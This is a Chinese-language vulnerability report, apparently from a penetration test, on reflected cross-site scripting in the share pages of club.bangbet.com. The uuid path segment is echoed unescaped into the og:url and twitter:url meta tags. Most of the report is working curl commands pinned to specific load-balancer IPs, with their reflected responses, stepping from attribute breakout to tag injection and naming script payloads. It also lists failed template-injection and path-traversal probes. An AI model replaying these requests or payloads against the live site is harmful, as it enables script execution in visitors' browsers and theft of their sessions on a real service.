# club.bangbet.com 分享页 uuid 段反射（meta og:url / twitter:url 属性未编码）

## 0. 前置条件
- 入口：`https://club.bangbet.com/share/<uuid>/<code>.html`
- 零认证、零 Cookie、零凭据；服务端 nginx + Spring/Thymeleaf 服务端渲染。
- **club 的 DNS 指向已下线的 CloudFront 分发**，直接访问拿到的是边缘错误页。必须把流量固定到仍承载该 vhost 的 bet-com ELB：
  - `63.176.89.47` / `63.190.29.214`
  - ELB 规范名：`bet-com-997695422.eu-central-1.elb.amazonaws.com`
- 执行机有系统代理时必须 `--noproxy '*'`，否则 `--resolve` 失效、流量回 CF。
- `code` 段是白名单：实测 `redabcgh` → 200；`zzz123` / `redabcdh` / `REDABCGH` → 404（548B nginx 页）。

## 1. 数据流（为什么成立）
uuid 路径段无任何格式校验，被原样回填进两个 meta 的 content 属性：

```html
<!-- 第 7 行 -->
<meta property="og:url" content="https://casino.bangbet.com.ng/share/7f3a9c1e-2b4d-4e6f-8a1b-0c1d3e4f5a6b/redabcgh.html"/>
<!-- 第 14 行 -->
<meta name="twitter:url" content="https://casino.bangbet.com.ng/share/7f3a9c1e-2b4d-4e6f-8a1b-0c1d3e4f5a6b/redabcgh.html"/>
```

同一次响应里出现两个 sink → grep 计数 ×2；体积差 = uuid 长度差 × 2 可作为旁证。

## 2. 基线
```bash
curl -sk --noproxy '*' --resolve club.bangbet.com:443:63.176.89.47 \
  https://club.bangbet.com/share/7f3a9c1e-2b4d-4e6f-8a1b-0c1d3e4f5a6b/redabcgh.html \
  -o base.html -w '%{http_code} %{size_download}\n'
# → HTTP/2 200, 53725B, server: nginx, 无 Set-Cookie
grep -n 'og:url\|twitter:url' base.html
```

## 3. 格式校验缺失（对照）
uuid 换成任意串 `arxrandom9988`：
```bash
curl -sk --noproxy '*' --resolve club.bangbet.com:443:63.176.89.47 \
  'https://club.bangbet.com/share/arxrandom9988/redabcgh.html' \
  -o /dev/null -w '%{http_code} %{size_download}\n'
# → 200, 53679B（比基线 -46B = uuid 长度差 ×2），无 400/格式校验
```

## 4. 属性闭合（双引号未转义）
```bash
curl -sk --noproxy '*' --resolve club.bangbet.com:443:63.176.89.47 \
  'https://club.bangbet.com/share/arx9988%22q/redabcgh.html'
```
回包：
```html
<meta property="og:url" content="https://casino.bangbet.com.ng/share/arx9988"q/redabcgh.html"/>
```
→ `"` 原样输出，未转 `&quot;`，属性可闭合。

## 5. 属性注入
```bash
curl -sk --noproxy '*' --resolve club.bangbet.com:443:63.176.89.47 \
  'https://club.bangbet.com/share/arx99%22%20data-arx%3D%221/redabcgh.html'
```
回包：
```html
<meta property="og:url" content="https://casino.bangbet.com.ng/share/arx99" data-arx="1/redabcgh.html"/>
```
→ 凭空生成新属性 `data-arx`。

## 6. 标签注入（证明可注入任意标签）
```bash
curl -sk --noproxy '*' --resolve club.bangbet.com:443:63.176.89.47 \
  'https://club.bangbet.com/share/arx99%22%3E%3Cb%3Earxtag%3C%2Fb%3E/redabcgh.html' \
  -o h1.html
grep -c '<b>arxtag</b>' h1.html    # → 2
```
回包第 7 行：
```html
<meta property="og:url" content="https://casino.bangbet.com.ng/share/arx99"><b>arxtag</b>/redabcgh.html"/>
```
→ `<b>` 被浏览器解析为真实 DOM 元素（og:url 与 twitter:url 各一次）。
据此把 payload 换成 `arx99"><img src=x onerror=alert(document.domain)>` 或 `"><script>...</script>` 即可执行 JS。

## 7. 边界字符直出
`uuid=arx99%3C%2Fscript%3E` → 回包原样 `arx99</script>/redabcgh.html`；`%3Cb%3E` → 原样 `<b>`。

## 8. 阴性边界（已证否，别重复走）
| 路线 | 实测 | 结论 |
|---|---|---|
| code 段注入 | `zzz123` / `redabcdh` / `REDABCGH` → 404 548B | 白名单固定值，不可注入 |
| Thymeleaf SSTI | `uuid=__${7*7}__`（原文与 `%24%7B7*7%7D`）→ 200 原样回显，全文无 `49` | 路径段只做数据绑定，不进表达式求值 |
| 模板路径穿越 | `code=..%2F..%2Fetc%2Fpasswd` → 403 nginx；双编码 → 404 | 被边缘挡 |

## 9. 判据与失败排查
- 成立：双引号原样 → 属性闭合 → 新属性出现 → `<b>` 成为真实元素（三级递进，任一以上即可报，建议做到第 6 步）。
- 不成立：回包把 `" < > /script` 转成 `&quot; &lt; &gt;`，或 uuid 段返回 400/404，或注入标签未解析。
- 常见失败：忘 `--noproxy '*'`/`--resolve` 打到 CF 边缘；code 段用了非白名单值；目标已修（实体编码）。

## 10. 取证记录
2026-11-12 17:58–18:00 UTC，ARTEX 工作机 bash + curl 8.x（UA=`$ARTEX_UA`）；产物 `/opt/artex/data/tasks/41/i10054/{base_*.html,c1..c5,d1..d5,e1..e3,f1_attrinj.html,h1_tag.html,g1,g2}`。